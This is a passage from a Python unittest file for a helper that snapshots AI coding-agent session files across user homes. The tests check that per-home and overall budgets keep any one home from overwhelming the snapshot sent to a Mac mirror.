            os.chmod(grok, 0o755)
        reasons = {o["path"]: o["reason"] for o in snap["omitted"]}
        # Inside a directory it may list but not search, the file is a
        # candidate whose stat fails; a directory it may not list at all is
        # reported itself. Neither reads as an empty result.
        self.assertIn(session + "/state.json", reasons)
        self.assertIn(grok, reasons)
        # Paths that simply do not exist stay out of omitted.
        for path in reasons:
            self.assertTrue(path.startswith(session) or path == grok, path)

    @unittest.skipIf(os.geteuid() == 0, "root lists a chmod 000 directory anyway")
    def test_unlistable_home_is_omitted_not_only_warned(self):
        self.put(self.EVENTS, record('{"t":1}'))
        os.chmod(self.home, 0)
        try:
            snap = helper.snapshot()
        finally:
            os.chmod(self.home, 0o755)
        homes = [o for o in snap["omitted"] if o["path"] == self.home]
        self.assertEqual(len(homes), 1)
        self.assertTrue(homes[0]["reason"].startswith("cannot list"))
        self.assertTrue(any(w.startswith("cannot list home") for w in snap["warnings"]))

    def test_homes_and_shape(self):
        snap = helper.snapshot()
        self.assertEqual([h["path"] for h in snap["homes"]], [self.home])
        self.assertTrue(snap["homes"][0]["user"])
        self.assertNotIn("sessions", snap)
        self.assertEqual(snap["processes"], [])
        self.assertFalse(snap["processes_failed"])


def reader_tail(data, start):
    """A port of ClaudeCodeMonitor.tail(of:startingAt:) over bytes.

    It doubles from `start` until the window holds a newline with at least
    one byte after it, returns everything after that newline, reads from 0
    as complete, and gives up (None) at the ceiling.
    """
    size = len(data)
    window = min(start, helper.MAX_TAIL_BYTES)
    while True:
        offset = size - window if size > window else 0
        text = data[offset:]
        if offset == 0:
            return text
        newline = text.find(b"\n")
        if newline != -1 and text[newline + 1:]:
            return text[newline + 1:]
        if window >= helper.MAX_TAIL_BYTES:
            return None
        window = min(window * 2, helper.MAX_TAIL_BYTES)


class SnapshotBudgetTests(unittest.TestCase):
    """One home's owner chooses how much state it holds, so a snapshot
    takes a bounded amount from each home and in total. What is left over
    is omitted, never shipped empty, and ships on a later snapshot once
    what did ship costs nothing to repeat."""

    def setUp(self):
        stop_the_clock(self)
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-budget-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.a = os.path.join(self.base, "a")
        self.b = os.path.join(self.base, "b")
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.a + ":" + self.b})
        env.start()
        self.addCleanup(env.stop)
        ps = mock.patch.object(helper, "agent_processes", return_value=[])
        ps.start()
        self.addCleanup(ps.stop)
        forget_snapshots()
        self.addCleanup(forget_snapshots)

    def put(self, path, data):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as handle:
            handle.write(data)
        return path

    def summaries(self, home, count, size):
        return [self.put(os.path.join(home, ".grok", "sessions", "w", "s%03d" % i, "summary.json"),
                         b"{" + b" " * (size - 2) + b"}") for i in range(count)]

    def shipped_bytes(self, snap, home):
        return sum(len(data) for item in snap["files"] if item["path"].startswith(home + "/")
                   for _, data in decode_chunks(item))

    def test_one_home_cannot_crowd_out_another(self):
        planted = self.summaries(self.a, 10, 1000)
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        with mock.patch.object(helper, "HOME_BYTES_BUDGET", 3000), \
                mock.patch.object(helper, "SNAPSHOT_BYTES_BUDGET", 5000):
            snap = helper.snapshot()
            self.assertLessEqual(self.shipped_bytes(snap, self.a), 3000)
            self.assertIn(other, [item["path"] for item in snap["files"]])
            over = [entry["path"] for entry in snap["omitted"] if "budget" in entry["reason"]]
            self.assertEqual(len(over), 7)
            self.assertTrue(set(over) <= set(planted))
            # Once shipped, a file costs nothing to list again, so the rest
            # follow on later snapshots.
            listed = set()
            for _ in range(4):
                listed |= set(item["path"] for item in snap["files"] if item["chunks"] or
                              item["path"] in listed)
                snap = helper.snapshot()
            listed |= set(item["path"] for item in snap["files"])
        self.assertTrue(set(planted) <= listed)

    def test_the_snapshot_total_is_bounded_across_homes(self):
        self.summaries(self.a, 3, 1000)
        self.summaries(self.b, 3, 1000)
        with mock.patch.object(helper, "HOME_BYTES_BUDGET", 3000), \
                mock.patch.object(helper, "SNAPSHOT_BYTES_BUDGET", 4000):
            snap = helper.snapshot()
        self.assertLessEqual(self.shipped_bytes(snap, self.a) + self.shipped_bytes(snap, self.b),
                             4000)
        self.assertEqual(len([e for e in snap["omitted"] if "budget" in e["reason"]]), 2)

    def test_file_count_per_home_is_bounded(self):
        self.summaries(self.a, 5, 10)
        with mock.patch.object(helper, "MAX_FILES_PER_HOME", 3):
            snap = helper.snapshot()
        self.assertEqual(len(snap["files"]), 3)
        self.assertEqual(len([e for e in snap["omitted"] if "budget" in e["reason"]]), 2)

    def recordless(self, home, count, size=helper.MAX_TAIL_BYTES + 4096):
        """Transcripts with no line break in them, sparse, so they take no
        disk however large they are."""
        made = []
        for index in range(count):
            path = self.put(os.path.join(home, ".claude", "projects", "p", "s%03d.jsonl" % index),
                            b'{"type":"user"')
            os.truncate(path, size)
            made.append(path)
        return made

    def counted(self):
        reads = CountedReads()
        with mock.patch("builtins.open", reads):
            snap = helper.snapshot()
        return snap, reads, dict((item["path"], item["reason"]) for item in snap["omitted"])

    def test_what_is_read_for_nothing_counts_against_its_home(self):
        # Only bytes shipped were counted, so files that end in an omission
        # cost nothing, however many there were: 8 MB read for each of
        # sixteen thousand, on every poll.
        planted = self.recordless(self.a, 40)
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        snap, reads, reasons = self.counted()
        self.assertLessEqual(reads.total(self.a), helper.HOME_BYTES_BUDGET)
        self.assertIn("complete record", reasons[planted[0]])
        self.assertIn("ships later", reasons[planted[-1]])
        self.assertEqual(set(planted), set(reasons))
        self.assertEqual([item["path"] for item in snap["files"]], [other])

    def test_what_is_read_past_what_ships_counts_too(self):
        # A long partial record ahead of a short whole one: all of the
        # window is read, and a few bytes of it ship.
        rollouts = []
        for index in range(12):
            path = self.put(os.path.join(self.a, ".codex", "sessions", "2026", "12", "23",
                                         "rollout-%02d.jsonl" % index), b'{"type":"session_meta"}\n')
            os.truncate(path, 6 * 1024 * 1024)
            with open(path, "ab") as handle:
                handle.write(b'\n{"x":1}\n')
            rollouts.append(path)
        snap, reads, reasons = self.counted()
        self.assertLessEqual(reads.total(self.a), helper.HOME_BYTES_BUDGET)
        self.assertLess(self.shipped_bytes(snap, self.a), 1000)
        shipped = [item["path"] for item in snap["files"]]
        self.assertTrue(shipped)
        self.assertEqual(sorted(shipped + list(reasons)), rollouts)
        # They still all ship, a few each time.
        for _ in range(4):
            snap, _, reasons = self.counted()
        self.assertEqual([item["path"] for item in snap["files"]], rollouts)

    def test_growth_read_and_then_not_used_counts_too(self):
        path = self.put(os.path.join(self.a, ".grok", "sessions", "w", "s", "events.jsonl"),
                        b'{"x":1}\n' * 100000)
        helper.snapshot()
        # One record wider than the reader's window, so the growth cannot
        # simply be appended and the whole tail is read again.
        with open(path, "ab") as handle:
            handle.write(b"y" * 1100000 + b"\n")
        size, info = 1100001, os.stat(path)
        spec = [spec for spec in helper.SPECS if spec.pattern.endswith("events.jsonl")][0]
        meter = [0]
        reset, _, _ = helper.file_chunks(spec, path, info.st_size, info.st_mtime,
                                         helper.SHIPPED[path], None, meter)
        self.assertTrue(reset)
        self.assertGreater(meter[0], 2 * size)

    def test_a_file_with_no_complete_record_is_not_read_again_until_it_changes(self):
        planted = self.recordless(self.a, 3)
        unfinished = self.put(os.path.join(self.a, ".grok", "sessions", "w", "s", "events.jsonl"),
                              b'{"still being written')
        _, reads, reasons = self.counted()
        self.assertEqual(sorted(reasons), sorted(planted + [unfinished]))
        self.assertGreater(reads.total(self.a), 3 * helper.MAX_TAIL_BYTES)
        for _ in range(2):
            _, reads, known = self.counted()
            self.assertEqual(reads.total(self.a), 0)
            # Omitted for the same reason each time, never silently.
            self.assertEqual(known, reasons)
        # A new time or a new size is a new file to read.
        os.utime(planted[0], (time.time() - 5, time.time() - 5))
        with open(unfinished, "ab") as handle:
            handle.write(b'"}\n')
        snap, reads, reasons = self.counted()
        self.assertEqual(reads.total(planted[0]), helper.MAX_TAIL_BYTES)
        self.assertEqual(reads.total(planted[1]), 0)
        self.assertEqual(sorted(reasons), planted)
        self.assertIn(unfinished, [item["path"] for item in snap["files"]])

    def test_what_held_no_record_is_remembered_only_while_it_is_listed(self):
        planted = self.recordless(self.a, 3)
        with mock.patch.object(helper.platform, "node", side_effect=RuntimeError("synthetic")):
            self.assertRaises(RuntimeError, helper.snapshot)
        # A snapshot that never reached the Mac taught it nothing.
        self.assertEqual(helper.BARREN, {})
        helper.snapshot()
        self.assertEqual(sorted(helper.BARREN), planted)
        os.remove(planted[0])
        old = time.time() - helper.DISCOVERY_WINDOW_SECONDS - 60
        os.utime(planted[1], (old, old))
        helper.snapshot()
        self.assertEqual(sorted(helper.BARREN), planted[2:])

    def test_an_error_while_reading_is_never_remembered(self):
        path = self.put(os.path.join(self.a, ".grok", "sessions", "w", "s", "events.jsonl"),
                        b'{"x":1}\n')
        with mock.patch.object(helper, "tail_window", return_value=None):
            self.assertIn(path, self.counted()[2])
        self.assertEqual(helper.BARREN, {})
        self.assertIn(path, [item["path"] for item in helper.snapshot()["files"]])

    def test_files_that_end_in_an_omission_count_as_files(self):
        planted = self.recordless(self.a, 6, size=100)
        with mock.patch.object(helper, "MAX_FILES_PER_HOME", 4):
            for _ in range(2):
                reasons = self.counted()[2]
                self.assertEqual(len([path for path in planted if "file budget" in reasons[path]]), 2)
                self.assertEqual(len(helper.BARREN), 4)

    def test_a_whole_file_too_large_says_so_and_costs_nothing(self):
        path = os.path.join(self.a, ".local", "share", "opencode", "opencode.db")
        self.put(path, b"x")
        os.truncate(path, 1 << 40)
        _, reads, reasons = self.counted()
        self.assertEqual(reasons, {path: "too large"})
        self.assertEqual(reads.total(self.a), 0)

    def transcripts(self, home, count, size, tail=b'\n{"last":1}\n'):
        """Large transcripts with a short first and last line, sparse in
        between, as a hostile one is and as a long honest one mirrors."""
        made = []
        for index in range(count):
            path = self.put(os.path.join(home, ".claude", "projects", "p", "t%03d.jsonl" % index),
                            b'{"type":"user","timestamp":"2026-10-01T10:00:00.000Z"}\n')
            os.truncate(path, size - len(tail))
            with open(path, "ab") as handle:
                handle.write(tail)
            made.append(path)
        return made

    def fill(self, snap, home=""):
        """What RemoteMirror.estimatedFill charges for a snapshot whose
        fresh files the mirror holds nothing of: each gap before a chunk,
        in offset order, up to the reach past which the Mac's file system
        makes a hole of it instead."""
        total = 0
        for item in snap["files"]:
            end = 0 if item["reset"] else item["size"]
            if item["path"].startswith(home):
                for offset, data in sorted(decode_chunks(item)):
                    total += min(max(offset - end, 0), 16 * 1024 * 1024)
                    end = max(end, offset + len(data))
        return total

    def listed_under(self, snap, home):
        return [item["path"] for item in snap["files"] if item["path"].startswith(home + "/")]

    def test_the_fill_estimate_is_the_macs(self):
        mib = 1024 * 1024
        for chunks, fill in (([], 0), ([(0, b"whole")], 0), ([(5 * mib, b"tail")], 5 * mib),
                             ([(16 * mib, b"tail")], 16 * mib), ([(900 * mib, b"tail")], 16 * mib),
                             ([(0, b"head"), (5 * mib, b"tail")], 5 * mib - 4),
                             ([(5 * mib, b"tail"), (0, b"head")], 5 * mib - 4),
                             ([(0, b"head and tail"), (4, b" and tail")], 0),
                             ([(0, b"head"), (4, b"tail")], 0)):
            self.assertEqual(helper.fill_estimate(chunks), fill, chunks)

    def test_fill_budgets_fit_the_macs(self):
        # RemoteMirror's names and numbers for the same three.
        self.assertEqual(helper.ZERO_FILL_REACH, 16 * 1024 * 1024)
        self.assertEqual(helper.HOME_FILL_BUDGET, 512 * 1024 * 1024)
        self.assertEqual(helper.SNAPSHOT_FILL_BUDGET, 1536 * 1024 * 1024)

    def test_one_homes_sparse_transcripts_never_cost_the_mac_more_than_its_share(self):
        # A few hundred bytes ship of each, so every byte budget passed
        # them, while the gap between head and tail made the Mac allocate
        # and free 16 MB for each, and refuse the whole host's snapshot.
        planted = self.transcripts(self.a, 130, 17 * 1024 * 1024)
        other = self.transcripts(self.b, 1, 17 * 1024 * 1024)
        snap, _, reasons = self.counted()
        self.assertLessEqual(self.fill(snap, self.a), helper.HOME_FILL_BUDGET)
        self.assertGreater(self.fill(snap, self.a), helper.HOME_FILL_BUDGET * 3 // 4)
        self.assertEqual(self.listed_under(snap, self.b), other)
        self.assertEqual(sorted(self.listed_under(snap, self.a) + list(reasons)), planted)
        self.assertTrue(all("ships later" in reason for reason in reasons.values()), reasons)
        # Left for later without being read first.
        shipped = len(self.listed_under(snap, self.a))
        _, reads, _ = self.counted()
        self.assertLessEqual(len([path for path in reads.read if path.startswith(self.a)]), shipped)

    def test_a_home_of_long_transcripts_all_ship_over_a_few_snapshots(self):
        lines = b"\n" + b"".join(b'{"i":%d}\n' % index for index in range(2000))
        planted = self.transcripts(self.a, 90, 20 * 1024 * 1024, tail=lines)
        ships = collections.Counter()
        for _ in range(4):
            snap, _, reasons = self.counted()
            self.assertLessEqual(self.fill(snap), helper.HOME_FILL_BUDGET)
            ships.update(item["path"] for item in snap["files"] if item["chunks"])
            self.assertEqual(sorted(self.listed_under(snap, self.a) + list(reasons)), planted)
        self.assertEqual(reasons, {})
        # Each once: what shipped is unchanged from then on, and costs nothing.
        self.assertEqual(ships, collections.Counter(planted))
        self.assertEqual(self.fill(snap), 0)

    def test_fill_is_bounded_in_all_and_who_missed_it_goes_first(self):
        homes = [os.path.join(self.base, name) for name in ("c", "d", "e", "f")]
        for home in homes:
            self.transcripts(home, 40, 17 * 1024 * 1024)
        with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": ":".join(homes)}):
            first, _, _ = self.counted()
            self.assertLessEqual(self.fill(first), helper.SNAPSHOT_FILL_BUDGET)
            self.assertEqual(self.listed_under(first, homes[-1]), [])
            second, _, _ = self.counted()
            self.assertTrue(self.listed_under(second, homes[-1])[0].startswith(homes[-1]))
            self.assertLessEqual(self.fill(second), helper.SNAPSHOT_FILL_BUDGET)

    def test_growth_costs_no_fill_unless_it_ships_fresh(self):
        # "t000" has shipped, and everything after it takes all the fill
        # there is. Appending to a mirror opens no gap, so it still ships.
        grown, = self.transcripts(self.a, 1, 17 * 1024 * 1024)
        helper.snapshot()
        others = self.transcripts(self.a, 6, 17 * 1024 * 1024)[1:]
        with open(grown, "ab") as handle:
            handle.write(b'{"more":1}\n')
        os.rename(grown, os.path.join(os.path.dirname(grown), "z.jsonl"))
        helper.SHIPPED[os.path.join(os.path.dirname(grown), "z.jsonl")] = helper.SHIPPED.pop(grown)
        grown = os.path.join(os.path.dirname(grown), "z.jsonl")
        with mock.patch.object(helper, "HOME_FILL_BUDGET", 32 * 1024 * 1024):
            snap, _, reasons = self.counted()
            self.assertEqual(self.listed_under(snap, self.a), others[:2] + [grown])
            self.assertEqual(sorted(reasons), others[2:])
            item = [item for item in snap["files"] if item["path"] == grown][0]
            self.assertFalse(item["reset"])
            self.assertEqual(decode_chunks(item)[0][1], b'{"more":1}\n')
            # A record too wide for what the mirror holds ships it all
            # again, gap and all, and that does draw on the budget, which the
            # next two of the others have used up by then.
            with open(grown, "ab") as handle:
                handle.write(b"y" * 1100000 + b"\n")
            snap, _, reasons = self.counted()
            self.assertLessEqual(self.fill(snap), 32 * 1024 * 1024)
            self.assertIn("ships later", reasons[grown])

    def locks(self, home, count):
        presence = os.path.join(home, ".gemini", "antigravity-cli", "presence")
        os.makedirs(presence, exist_ok=True)
        for index in range(count):
            open(os.path.join(presence, "c%05d.lock" % index), "w").close()
        return presence

    def records(self, snap, home):
        """What `home` adds to RemoteSnapshot.decode's record count."""
        def mine(path):
            return path == home or path.startswith(home + "/")
        return (sum(1 + len(item["chunks"]) for item in snap["files"] if mine(item["path"]))
                + len([d for d in snap["dirs"] if mine(d["path"])])
                + len([o for o in snap["omitted"] if mine(o["path"])]))

    def test_records_per_home_are_bounded_and_the_rest_summarised(self):
        # Empty files cost nothing against the byte budgets, and each one
        # was a record on its own. The Mac refuses a snapshot past 200,000
        # records, and with it the whole host.
        self.locks(self.a, 300)
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        with mock.patch.object(helper, "MAX_RECORDS_PER_HOME", 50):
            snap = helper.snapshot()
        self.assertLessEqual(self.records(snap, self.a), 51)
        summary = [o for o in snap["omitted"] if o["path"] == self.a]
        self.assertEqual(len(summary), 1)
        self.assertIn("record budget", summary[0]["reason"])
        self.assertIn(other, [item["path"] for item in snap["files"]])

    def test_omissions_count_against_a_homes_records(self):
        self.locks(self.a, 300)
        self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        unreadable = os.path.join(self.b, ".codex", "sessions", "2026")
        os.makedirs(unreadable)
        os.chmod(unreadable, 0)
        self.addCleanup(os.chmod, unreadable, 0o755)
        with mock.patch.object(helper, "MAX_FILES_PER_HOME", 3), \
                mock.patch.object(helper, "MAX_RECORDS_PER_HOME", 40):
            snap = helper.snapshot()
        self.assertLessEqual(self.records(snap, self.a), 41)
        self.assertEqual(len([f for f in snap["files"] if f["path"].startswith(self.a)]), 3)
        # The other home's file and its own omission are still there.
        self.assertTrue([o for o in snap["omitted"] if o["path"] == unreadable])
        self.assertTrue([f for f in snap["files"] if f["path"].startswith(self.b + "/")])

    def test_the_records_of_all_homes_are_bounded_in_total(self):
        self.locks(self.a, 100)
        self.locks(self.b, 100)
        with mock.patch.object(helper, "MAX_RECORDS_PER_HOME", 80), \
                mock.patch.object(helper, "SNAPSHOT_RECORDS_BUDGET", 100):
            snap = helper.snapshot()
        self.assertLessEqual(self.records(snap, self.a) + self.records(snap, self.b), 102)
        # Each home's share leaves the rest of the total to the other.
        self.assertGreater(self.records(snap, self.a), 10)
        self.assertGreater(self.records(snap, self.b), 10)

    def test_one_huge_directory_is_listed_only_up_to_the_walk_budget(self):
        presence = self.locks(self.a, 100)
        with mock.patch.object(helper, "MAX_WALK_ENTRIES", 20):
            snap = helper.snapshot()
        self.assertLessEqual(len([f for f in snap["files"] if f["path"].startswith(presence)]), 20)
        note = [o for o in snap["omitted"] if o["path"] == presence]
        self.assertEqual(len(note), 1)
        self.assertIn("walk budget", note[0]["reason"])

    def test_a_long_path_draws_more_on_the_walk_budget(self):
        # Every name found is held as a whole path, and going by descriptor
        # there is no limit to how long that is: a hundred thousand names
        # twenty directories down were hundreds of megabytes.
        sessions = os.path.join(self.a, ".codex", "sessions")
        short, long = os.path.join(sessions, "s"), os.path.join(sessions, *["d" * 200] * 3)
        for directory in (short, long):
            for index in range(60):
                self.put(os.path.join(directory, "rollout-%02d.jsonl" % index), b'{"x":1}\n')
        sizes, real = [], helper.HomeWalk.list

        def sized(walk, directory, directories=False):
            names = real(walk, directory, directories)
            sizes.append((directory, len(names)))
            return names
        with mock.patch.object(helper.HomeWalk, "list", sized), \
                mock.patch.object(helper, "MAX_WALK_ENTRIES", 100):
            for directory, whole in ((short, True), (long, False)):
                walk = helper.HomeWalk(self.a)
                found = helper.matching(directory, "rollout-*", walk)
                self.assertEqual(len(found) == 60, whole)
                self.assertLessEqual(sum(len(path) for path in found), 100 * 512)
                self.assertEqual(directory in walk.unreadable, not whole)
            snap = helper.snapshot()
        # Read in part or not at all, and said to be.
        self.assertTrue([item for item in snap["omitted"] if "walk budget" in item["reason"]])
        # At the real budget nothing of either is missed.
        self.assertEqual(len(helper.snapshot()["files"]), 60 + 60 * helper.mirrorable(
            os.path.join(long, "rollout-00.jsonl")))

    def test_what_a_walk_worked_out_goes_with_its_home(self):
        self.put(os.path.join(self.a, ".claude", "projects", "p", "s.jsonl"), b'{"x":1}\n')
        walks, real = [], helper.HomeWalk.turn

        def turn(walk, *args):
            walks.append(walk)
            return real(walk, *args)
        with mock.patch.object(helper, "cross_user", return_value=os.geteuid()), \
                mock.patch.object(helper.HomeWalk, "turn", turn):
            self.assertTrue(helper.snapshot()["files"])
        self.assertEqual([len(walk.places) for walk in walks if walk.home == self.a], [1, 1])

    def mac_records(self, snap):
        """RemoteSnapshot.decode's count, which must stay within 200,000."""
        return (len(snap["homes"]) + len(snap["files"]) + len(snap["dirs"])
                + len(snap["omitted"]) + len(snap["warnings"]) + len(snap["processes"])
                + sum(len(item["chunks"]) for item in snap["files"])
                + sum(len(process["open"]) for process in snap["processes"]))

    def test_a_home_of_many_empty_files_is_summarised_at_the_real_share(self):
        self.locks(self.a, helper.MAX_RECORDS_PER_HOME + 3000)
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        snap = helper.snapshot()
        self.assertLessEqual(self.records(snap, self.a), helper.MAX_RECORDS_PER_HOME + 1)
        self.assertTrue([o for o in snap["omitted"] if o["path"] == self.a])
        self.assertIn(other, [item["path"] for item in snap["files"]])

    @unittest.skipUnless(os.environ.get("SWARMBAR_SLOW_TESTS") == "1",
                         "creates 210,000 files; set SWARMBAR_SLOW_TESTS=1")
    def test_hundreds_of_thousands_of_files_give_a_snapshot_the_mac_decodes(self):
        presence = self.locks(self.a, 0)
        for index in range(210000):
            os.close(os.open(os.path.join(presence, "c%06d.lock" % index),
                             os.O_CREAT | os.O_WRONLY, 0o644))
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        snap = json.loads(helper.json_line(helper.snapshot()))
        self.assertLessEqual(self.mac_records(snap), 200000)
        self.assertIn(other, [item["path"] for item in snap["files"]])

    def test_record_budgets_fit_the_macs_limit(self):
        # RemoteSnapshot.Limits.standard.records, which also counts homes,
        # warnings, processes and their open files.
        mac_records = 200000
        self.assertLessEqual(helper.SNAPSHOT_RECORDS_BUDGET, mac_records * 2 // 3)
        # A home within its file budget is never cut short by its records:
        # a file is at most three (itself, a head and a tail).
        self.assertGreaterEqual(helper.MAX_RECORDS_PER_HOME, 3 * helper.MAX_FILES_PER_HOME)

    def backups(self, home, count):
        os.makedirs(home, exist_ok=True)
        for index in range(count):
            open(os.path.join(home, ".claude-backup-%05d" % index), "w").close()

    def test_backup_named_roots_warn_only_up_to_a_homes_share(self):
        # One warning per backup-looking name, which the home's owner may
        # create by the hundred thousand, and the Mac counts each.
        self.backups(self.a, 40)
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        with mock.patch.object(helper, "MAX_ROOT_WARNINGS_PER_HOME", 3):
            snap = helper.snapshot()
        mine = [w for w in snap["warnings"] if self.a in w]
        self.assertLessEqual(len(mine), 4)
        self.assertTrue([w for w in mine if "37 more" in w])
        self.assertIn(other, [item["path"] for item in snap["files"]])

    def test_warnings_are_bounded_in_total(self):
        self.backups(self.a, 30)
        self.backups(self.b, 30)
        with mock.patch.object(helper, "MAX_WARNINGS", 5):
            snap = helper.snapshot()
        self.assertLessEqual(len(snap["warnings"]), 5)
        self.assertIn("not listed", snap["warnings"][-1])

    def test_a_huge_top_level_is_only_partly_looked_at_for_claude_roots(self):
        # Listing and sorting a whole home on every snapshot let its owner
        # grow every snapshot's time and size. Past the share the home is
        # summarised, which keeps its mirror as it was.
        self.put(os.path.join(self.a, ".claude", "projects", "p", "s.jsonl"), b"{}\n")
        for index in range(50):
            open(os.path.join(self.a, "f%03d" % index), "w").close()
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        listed = []
        real = os.scandir

        def counting(path):
            iterator = real(path)

            class Counted(object):
                def __enter__(self):
                    iterator.__enter__()
                    return self

                def __exit__(self, *info):
                    return iterator.__exit__(*info)

                def __iter__(self):
                    for entry in iterator:
                        if path == self_a:
                            listed.append(entry.name)
                        yield entry
            return Counted()
        self_a = self.a
        with mock.patch.object(helper, "MAX_ROOT_LISTING", 20), \
                mock.patch.object(helper.os, "scandir", counting):
            snap = helper.snapshot()
        self.assertTrue([o for o in snap["omitted"] if o["path"] == self.a])
        self.assertFalse([f for f in snap["files"] if f["path"].startswith(self.a + "/")])
        self.assertIn(other, [item["path"] for item in snap["files"]])
        self.assertTrue([w for w in snap["warnings"] if self.a in w and "partly" in w])
        # Only the share of names was read, however many there are, and
        # one more where home_entries learns that the home opens.
        self.assertLessEqual(len(listed), 22)

    def test_no_listing_reads_a_whole_home_top_level(self):
        # Checking that a home can be listed only needs it opened, so no
        # listing primitive may read more than a bounded share of the names
        # its owner put there, however many there are.
        os.makedirs(self.a)
        os.makedirs(self.b)
        for index in range(300):
            open(os.path.join(self.a, "f%03d" % index), "w").close()
        listed = []
        real_listdir, real_scandir = os.listdir, os.scandir
        home = self.a

        def counting_listdir(path="."):
            names = real_listdir(path)
            if path == home:
                listed.extend(names)
            return names

        def counting_scandir(path="."):
            iterator = real_scandir(path)

            class Counted(object):
                def __enter__(self):
                    iterator.__enter__()
                    return self

                def __exit__(self, *info):
                    return iterator.__exit__(*info)

                def __iter__(self):
                    return self

                def __next__(self):
                    entry = next(iterator)
                    if path == home:
                        listed.append(entry.name)
                    return entry
            return Counted()
        with mock.patch.object(helper, "MAX_ROOT_LISTING", 20), \
                mock.patch.object(helper.os, "listdir", counting_listdir), \
                mock.patch.object(helper.os, "scandir", counting_scandir):
            snap = helper.snapshot()
        self.assertIn(self.a, [item["path"] for item in snap["homes"]])
        self.assertLessEqual(len(listed), 2 * 21)

    def test_an_unlistable_home_is_still_an_omission(self):
        os.makedirs(self.a)
        real, home = os.scandir, self.a

        def refusing(path="."):
            if path == home:
                raise PermissionError(13, "Permission denied")
            return real(path)
        with mock.patch.object(helper.os, "scandir", refusing):
            snap = helper.snapshot()
        self.assertIn(self.a, [item["path"] for item in snap["omitted"]])
        self.assertTrue([w for w in snap["warnings"] if "cannot list home %s" % self.a in w])

    def escaped_names(self, home, count):
        """Transcripts under a project name json_line writes as escapes,
        six bytes for every byte of it, as a non-UTF-8 name would be."""
        project = "\x01" * 200
        return [self.put(os.path.join(home, ".claude", "projects", project, "s%04d.jsonl" % i),
                         b'{"x":1}\n') for i in range(count)]

    def test_one_homes_paths_cannot_overflow_the_reply(self):
        # Records are counted, but a path is its owner's to name, and its
        # escapes made a line the Mac refused whole, every user with it.
        planted = self.escaped_names(self.a, 100)
        other = self.put(os.path.join(self.b, ".grok", "active_sessions.json"), b"{}")
        written = sum(helper.encoded_size(path) for path in planted)
        with mock.patch.object(helper, "MAX_TEXT_BYTES_PER_HOME", 20000):
            line = helper.json_line(helper.snapshot())
        self.assertGreater(written, 5 * 20000)
        # The home's records are its share and its one summary at most.
        self.assertLess(len(line), 20000 + 8000)
        snap = json.loads(line)
        summary = [item for item in snap["omitted"] if item["path"] == self.a]
        self.assertEqual(len(summary), 1)
        self.assertIn(other, [item["path"] for item in snap["files"]])

    def test_all_homes_together_cannot_overflow_the_reply(self):
        self.escaped_names(self.a, 40)
        self.escaped_names(self.b, 40)
        with mock.patch.object(helper, "MAX_TEXT_BYTES_PER_HOME", 70000), \
                mock.patch.object(helper, "SNAPSHOT_TEXT_BUDGET", 90000):
            line = helper.json_line(helper.snapshot())
        self.assertLess(len(line), 90000 + 8000)
        snap = json.loads(line)
        # Each home keeps what it listed inside the total, and at most the
        # one that crossed it is summarised.
        self.assertTrue([item for item in snap["files"] if item["path"].startswith(self.a + "/")])
        self.assertEqual([item["path"] for item in snap["omitted"]
                          if item["path"] in (self.a, self.b)], [self.b])

    def test_a_warning_is_cut_to_its_bound(self):
        long_name = ".claude-backup-" + "\x01" * 200
        os.makedirs(os.path.join(self.a, long_name))
        with mock.patch.object(helper, "MAX_WARNING_BYTES", 300):
            snap = helper.snapshot()
        mine = [w for w in snap["warnings"] if w.startswith("skipped backup")]
        self.assertEqual(len(mine), 1)
        self.assertLessEqual(helper.encoded_size(mine[0]), 300)
        self.assertTrue(mine[0].endswith("(cut)"))

    def test_a_users_process_records_are_bounded_in_bytes(self):
        # A process record carries its args, cwd, open files and screen,
        # each its user's to size. Past a share the user is left out and
        # named, which the Mac reads as not looked at, not as ended.
        def table(warnings, over, owners=None):
            return [
                {"pid": 10, "ppid": 1, "user": "big", "tty": "", "comm": "claude",
                 "args": "claude " + "\x01" * 5000, "cwd": "/h/big", "pane": None, "open": []},
                {"pid": 11, "ppid": 1, "user": "small", "tty": "", "comm": "claude",
                 "args": "claude", "cwd": "/h/small", "pane": None, "open": []},
            ]
        with mock.patch.object(helper, "agent_processes", side_effect=table), \
                mock.patch.object(helper, "MAX_PROCESS_BYTES_PER_USER", 4000):
            snap = helper.snapshot()
        self.assertEqual([entry["user"] for entry in snap["processes"]], ["small"])
        self.assertEqual(snap["processes_over"], ["big"])
        self.assertTrue([w for w in snap["warnings"] if "processes of big" in w])
        with mock.patch.object(helper, "agent_processes", side_effect=table), \
                mock.patch.object(helper, "MAX_PROCESS_BYTES", 4000):
            snap = helper.snapshot()
        # Smallest first, so the total leaves out the one that crowds it.
        self.assertEqual([entry["user"] for entry in snap["processes"]], ["small"])
        self.assertEqual(snap["processes_over"], ["big"])

    def test_the_whole_reply_fits_the_macs_line_cap(self):
        # The worst case of every part of the line, as json_line writes it:
        # chunks are base64 of the byte budget, every record's strings and
        # framing are the text budget, homes are root's to make (allow a
        # generous thousand, each a home entry, an omission and a summary
        # of a kilobyte, with the directories that names), then warnings and
        # processes at their bounds. A quarter of the Mac's 256 MB is left
        # over as margin.
        worst = (helper.SNAPSHOT_BYTES_BUDGET * 4 // 3 + helper.SNAPSHOT_TEXT_BUDGET
                 + 1000 * (3 * 1024 + helper.MAX_LEFT_OUT_BYTES)
                 + helper.MAX_WARNINGS * helper.MAX_WARNING_BYTES + helper.MAX_PROCESS_BYTES)
        self.assertLessEqual(worst, 256 * 1024 * 1024 * 3 // 4)
        # A whole home's records, each at its full count, fit its share
        # only when they are honest; the share is what bounds the rest.
        self.assertGreaterEqual(helper.SNAPSHOT_TEXT_BUDGET, 8 * helper.MAX_TEXT_BYTES_PER_HOME)

    def test_a_name_the_mac_cannot_hold_is_omitted_not_listed(self):
